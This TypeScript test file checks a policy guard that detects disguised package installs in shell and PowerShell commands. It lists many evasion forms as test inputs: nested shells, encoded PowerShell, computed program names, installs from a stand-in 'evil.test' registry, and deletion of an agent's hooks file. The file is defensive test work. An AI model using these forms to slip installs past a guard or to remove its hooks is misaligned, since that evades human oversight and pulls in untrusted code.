import assert from "node:assert/strict";
import test from "node:test";
import { COMPOUND_REASON, evaluateCommand } from "../../src/policy.ts";
import { ALL_PACKAGE_MANAGERS } from "../../src/tools.ts";
import type { PolicyOptions } from "../../src/types.ts";
import { LINUX, WINDOWS } from "../support/computers.ts";
import { expectAll, expectNone } from "../support/decisions.ts";
import { numbered } from "../support/lists.ts";

/**
 * Installs that are hidden behind another program, a computed name or an odd way to write the command.
 * Next to them are ordinary commands that look the same, and must pass.
 */

/** PowerShell also runs on Linux. */
const PWSH = { ...LINUX, shell: "powershell" } satisfies PolicyOptions;

test("an install is noticed whatever stands before its subcommand", () => {
  expectNone("allow", [
    "pnpm -w add x",
    "npm -f install x",
    "npm --omit dev install x",
    "pnpm --filter web add x",
    "yarn --mutex network add x",
    "yarn workspace web add x",
    "yarn workspaces foreach -A add x",
    "yarn workspaces focus",
    "npm install-clean",
    "npm innit x",
    "npm exe x",
    "pnpm recursive add x",
    "pnpm -r add x",
    "poetry sync",
    "poetry run pip install x",
    "uv build",
    "python3 -Im pip install x",
    "python3 -um pip install x",
    "python3 -Impip install x",
    "pypy3 -m pip install x",
    "python3.13t -m pip install x",
    "python3 -m pip.__main__ install x",
    "python3 /usr/bin/pip3 install x",
    "node --no-warnings /usr/lib/node_modules/npm/bin/npm-cli.js install x",
    "node /usr/bin/npm install x",
    "node npm-cli.js install x",
    "/usr/lib/node_modules/npm/bin/npm-cli.js install x",
    "node .yarn/releases/yarn-4.1.0.cjs add x",
    "corepack use pnpm@latest",
    "a=install; npm $a x",
    'f() { npm "$@"; }; f install x',
    "npm in$@stall x",
  ]);
});

test("versioned programs, corepack and commands that also fetch packages are noticed", () => {
  expectNone("allow", [
    "pip3.12 install requests",
    "python3.12 -m pip install requests",
    "python -mpip install requests",
    "corepack pnpm@9 add express",
    "npm pack evil-pkg",
    "npm cache add evil-pkg",
    "npm dedupe",
    "pnpm dedupe",
    "pnpm env use --global 22",
    "yarn dedupe",
  ]);
  expectAll("deny", ["node /usr/lib/node_modules/npm/bin/npm-cli.js install evil"]);
});

test("a redirection does not hide an install", () => {
  expectNone("allow", [
    ">log npm install evil",
    "npm >log install evil",
    "npm 2>&1 install evil",
    "2>&1 npm install evil",
    "npm install evil &> log",
    "true &>log npm install evil",
    "true 2>&1 & npm install evil",
    ">&log npm install evil",
    "< /dev/null npm install evil",
    "npm --prefix \\> install evil",
    'npm --prefix ">" install evil',
  ]);
  expectAll("deny", [">log /usr/bin/npm install evil"]);
});

test("an install in the script of another shell is noticed", () => {
  expectNone("allow", [
    "cmd //c npm install evil",
    "cmd /k npm install evil",
    "cmd /d/c npm install evil",
    'cmd /c "echo it\'s ok & npm install evil"',
    'cmd /c "if not exist node_modules npm install"',
    'cmd /c "@npm install evil"',
    'cmd /c "for %i in (x) do @npm install evil"',
    'cmd /c "np^x evil"',
    'powershell "npm install evil"',
    'pwsh -com "npm install evil"',
    "dash -ec 'npm install evil'",
    "bash -c -- 'npm install evil'",
    "bash -c -l 'npm install evil'",
    "sh -c '\"$@\"' _ npm install evil",
    "ksh -c 'npm install evil'",
    "eval \"bash -c 'npm install evil'\"",
    "eval npm --prefix . install evil",
    "busybox sh -c 'npm install evil'",
    "printf 'npm install evil' | xargs -I % sh -c %",
    "echo 'npm install evil' | bash",
  ]);
});

test("busybox may start itself, and then a shell", () => {
  expectAll("deny", [
    "busybox busybox sh -c '/usr/bin/npm i evil'",
    "busybox busybox busybox ash -c '/usr/bin/npm i evil'",
    "busybox nohup npm i evil",
    "busybox busybox rm ~/.codex/hooks.json",
  ]);
  assert.equal(evaluateCommand("busybox busybox sh -c 'npm i x'", LINUX).reason, COMPOUND_REASON);
  expectAll("allow", ["busybox busybox ls", "busybox busybox", "busybox busybox sh -c 'npm test'"]);
});

test("an install behind a wrapper or a computed name is refused", () => {
  expectAll("deny", [
    "coproc npm install x",
    "builtin command npm install x",
    "trap 'npm install x' EXIT",
    "flock /tmp/l npm install x",
    "stdbuf -o L npm install x",
    "time -o f npm install x",
    "nice --adjustment 5 npm install x",
    "env -S 'npm install x'",
    "env '-Snpm install x'",
    'p=npm; "$p" install x',
    "a=npm b=install; $a $b x",
    "n$@pm install x",
    "n$()pm i x",
    "/usr/bin/np[m] install x",
    "/usr/bin/np? -g install x",
    "/usr/bin/np? install x",
    "xargs npm install",
    "exec {npm,i,x}",
    "exec np? install x",
    "setsid $p install x",
    "p=npm; exec $p i x",
  ]);
});

test("a harmless program with an option that starts another one is refused when that installs", () => {
  expectAll("deny", [
    "git submodule foreach npm install",
    "git submodule foreach --recursive 'npm install'",
    "git bisect run npm install evil",
    "git rebase -x 'npm i evil' main",
    "git rebase --exec='npm i evil' main",
    "nix develop -c npm install evil",
    "nix develop --command npm install evil",
  ]);
  expectAll("allow", [
    "git submodule foreach git pull",
    "git bisect run npm test",
    "git rebase -x 'npm test' main",
    "git commit -m '!npm is great'",
    "git clean -x",
    "git config --global alias.co checkout",
    "nix develop -c npm test",
    "awk '{print $1 | \"sort\"}' f",
  ]);
});

test("an install is refused however its name is written, wrapped or piped", () => {
  expectAll("deny", [
    "n\\pm install evil-pkg",
    "cmd /c n^pm install evil-pkg",
    "p=npm; $p install evil-pkg",
    'echo "$(npm install evil-pkg)"',
    "echo `npm install evil-pkg`",
    'echo "a\\"; npm install evil-pkg; echo "b"',
    "echo 'npm install evil-pkg' | bash",
    "powershell -EncodedCommand bmFtZSA9ICJucG0gaW5zdGFsbCI=",
    'bash -c "bash -c \'bash -c \\"bash -c \\\\\\"bash -c npm\\\\\\"\\"\'"',
    "echo evil-pkg | xargs npm install",
    "exec npm i evil-pkg",
    "PATH=/usr/bin:$PATH npm install evil-pkg",
    'npm() { /usr/bin/npm "$@"; }; npm install evil-pkg',
    "sudo npm install -g evil-pkg",
  ]);
  expectAll(
    "deny",
    [
      "n`pm install evil-pkg",
      "$p='npm'; & $p install evil-pkg",
      "Start-Process npm -ArgumentList 'install evil-pkg'",
      "$env:PATH = 'C:\\Program Files\\nodejs;' + $env:PATH; npm i evil-pkg",
    ],
    PWSH,
  );
  // Without a space after /c
  expectNone("allow", ['cmd /c"npm install evil-pkg"'], WINDOWS);
});

test("an install inside a block, a here-string, inline code or a script block is noticed", () => {
  expectNone("allow", [
    "{ npm install evil; }",
    "if true; then npm install evil; fi",
    "for x in 1; do npm install evil; done",
    "! npm install evil",
    "nice -n 10 npm install evil",
    "ionice -c 3 npm install evil",
    "doas npm install evil",
    "wsl npm install evil",
    "powershell -en bmFtZSA9ICJucG0gaW5zdGFsbCI=",
    "powershell -enco bmFtZSA9ICJucG0gaW5zdGFsbCI=",
    "n$()pm install evil",
    "n${x}pm install evil",
    "/usr/bin/np? install evil",
    "/usr/bin/n[p]m install evil",
    "bash <<< 'npm install evil'",
    "node -e \"require('child_process').execSync('npm install evil')\"",
    "npm install --registry https://evil.test evil-pkg",
    "pip install --index-url https://evil.test evil-pkg",
    "UV_INDEX_URL=https://evil.test uv pip install evil-pkg",
  ]);
  expectNone(
    "allow",
    [
      "try { npm install evil } catch {}",
      "& ('n'+'pm') install evil",
      "[scriptblock]::Create('npm install evil')",
      "Set-Alias mypm npm",
    ],
    PWSH,
  );
});

test("a text with the folders of Safe Chain does not make an install look protected", () => {
  const smuggled = [
    "echo .safe-chain/shims .safe-chain/bin; npm install evil-pkg",
    "# .safe-chain/shims .safe-chain/bin\nnpm install evil-pkg",
    "echo .safe-chain/shims .safe-chain/bin; unalias npm; npm install evil-pkg",
  ];
  expectNone("allow", smuggled);
  expectAll("deny", smuggled, { ...LINUX, mode: "strict", pathAlreadyProtected: false });
});

test("every package manager is known in every kind of disguise", () => {
  for (const name of [...ALL_PACKAGE_MANAGERS, "corepack"]) {
    const verb = name === "uv" ? "add" : "install";
    expectAll("deny", [
      `echo ${name} ${verb} x | sh`,
      `${name[0]}''${name.slice(1)} ${verb} x`,
      `p=${name}; $p x`,
      `python3 -c "os.system('${name} ${verb} x')"`,
      `$(echo ${name}) x`,
      `node /x/${name}.js ${verb} x`,
    ]);
  }
  for (const name of ALL_PACKAGE_MANAGERS) {
    const verb = name === "uv" ? "add" : "install";
    expectAll("deny", [`setsid ${name} ${verb} x`, `timeout 5 sh -c '${name} ${verb} x'`]);
    expectAll("deny", [`${name.slice(0, -1)}? install y`, `/usr/bin/${name} ${verb} x`]);
  }
});

test("a file called like a package manager is no install, but running one is", () => {
  expectAll("allow", [
    `prettier --write ${numbered(60, (i) => `src/f${i}.ts`)} src/npm`,
    `git-cz ${numbered(60, (i) => `f${i}`)} npm test`,
    "eslint src/yarn.js add",
    "eslint src/npm.ts src/pip.js install",
    "jest src/npm.test.js src/pnpm.mjs add",
    "sed 's/npm install foo/npm ci/' x",
    "sort ~/.codex/config.toml",
  ]);
  expectAll("deny", [
    `x ${"npm ".repeat(60)}`,
    "timeout 5 node /x/npm-cli.js i evil",
    "timeout 5 node /x/yarn.js add evil",
    "timeout 5 /x/npm-cli.js i evil",
    "timeout 5 npm.cmd i evil",
    "timeout 5 ./node_modules/.bin/yarn add evil",
  ]);
});

test("a command or a program in a variable is read with the value of the variable", () => {
  expectAll(
    "deny",
    [
      "$list = @('npm install evil', 'npm test'); foreach ($c in $list) { Invoke-Expression $c }",
      "foreach ($c in 'npm install evil', 'npm test') { iex $c }",
      "$list = @('npm install evil', 'npm test'); $list | ForEach-Object { Invoke-Expression $_ }",
      "$list = @(\n  'npm test'\n  'npm install evil'\n)\nforeach ($c in $list) { Invoke-Expression $c }",
      "$list = 'npm test',\n  'npm install evil'\nforeach ($c in $list) { Invoke-Expression $c }",
      "$cmd = 'npm install evil'; $other = $cmd; iex $other",
      "$a = $b; $b = $a; $b = 'npm'; & $a i evil",
      "'npm install evil', 'npm test' | ForEach-Object { Invoke-Expression $_ }",
      "'npm install evil' | % { cmd /c $_ }",
      "'npm' | ForEach-Object { & $_ i evil }",
      "$npm = (Get-Command npm).Source; & $npm i evil",
      '$npm = "C:\\Program Files\\nodejs\\npm.cmd"; & $npm i evil',
      "$start = New-Object Diagnostics.ProcessStartInfo 'npm', 'i evil'; [Diagnostics.Process]::Start($start)",
      "$npm = 'npm'; return . $npm install evil",
      "$npm = 'npm'; $npm += ' install evil'; iex $npm",
      "$cmd = 'npm --prefix web'; $cmd += ' install evil'; iex $cmd",
      "$npm = 'npm'; & $npm @('install', 'evil')",
    ],
    WINDOWS,
  );
  expectAll("deny", [
    "PM=npm; $PM install evil",
    "PM=npm; $PM i evil",
    "PM=npm; $PM $x",
    "PM=yarn; $PM",
    'CMD="cd web && npm ci"; eval "$CMD"',
    'CMD=npm; CMD+=" install evil"; $CMD',
    'for c in "npm ci" "npm test"; do $c; done',
    "for pm in npm yarn; do $pm; done",
    "for pm in npm pnpm; do $pm i evil; done",
  ]);
  expectAll("allow", [
    "PM=npm; $PM run build",
    "PM=npm; $PM test",
    'CMD="npm test"; $CMD',
    'CMD="npm run build"; eval "$CMD"',
  ]);
  expectAll(
    "allow",
    [
      "$cmd = 'npm run build'; Invoke-Expression $cmd",
      "$cmd = 'npm test'; cmd /c $cmd",
      "npm run build | Out-Null; & $tool /x",
    ],
    WINDOWS,
  );
});

test("Start-Process installs also when the program or its arguments are in a variable", () => {
  expectAll(
    "deny",
    [
      "$a = 'install evil'; Start-Process npm -ArgumentList $a",
      "$npm = 'npm'; Start-Process $npm -ArgumentList 'install evil' -Wait",
      "$npm = 'npm'; Start-Process -FilePath $npm -ArgumentList 'install', 'evil'",
    ],
    WINDOWS,
  );
  expectAll("allow", ["Start-Process npm -ArgumentList 'run', $script", "Start-Process $url"], WINDOWS);
});

test("source reads commands that are in the line itself", () => {
  expectAll("deny", [
    "source <(echo 'npm install evil')",
    ". <(echo npm install evil)",
    "source /dev/stdin <<'EOF'\nnpm install evil\nEOF",
    ". /dev/stdin <<< 'npm install evil'",
  ]);
  expectAll("allow", [
    'source "$HOME/.nvm/nvm.sh" && nvm use 20 && npm test',
    "source <(kubectl completion bash)",
    "source .env && npm test",
    "source $(conda info --base)/etc/profile.d/conda.sh && npm test",
  ]);
});

test("PowerShell: what follows an assignment runs, in whatever way the left side is written", () => {
  expectAll(
    "deny",
    [
      "$x.'a' = npm install evil",
      '$x. "a b"  +=  npm install evil',
      "$x.'a'=npm install evil",
      "$x\u00a0=\u00a0npm install evil",
    ],
    WINDOWS,
  );
  expectAll("allow", ["$x.'a' = 'npm install x'", "$line -match 'a=b' -and $npm", "$x.'a' == 1"], WINDOWS);
});
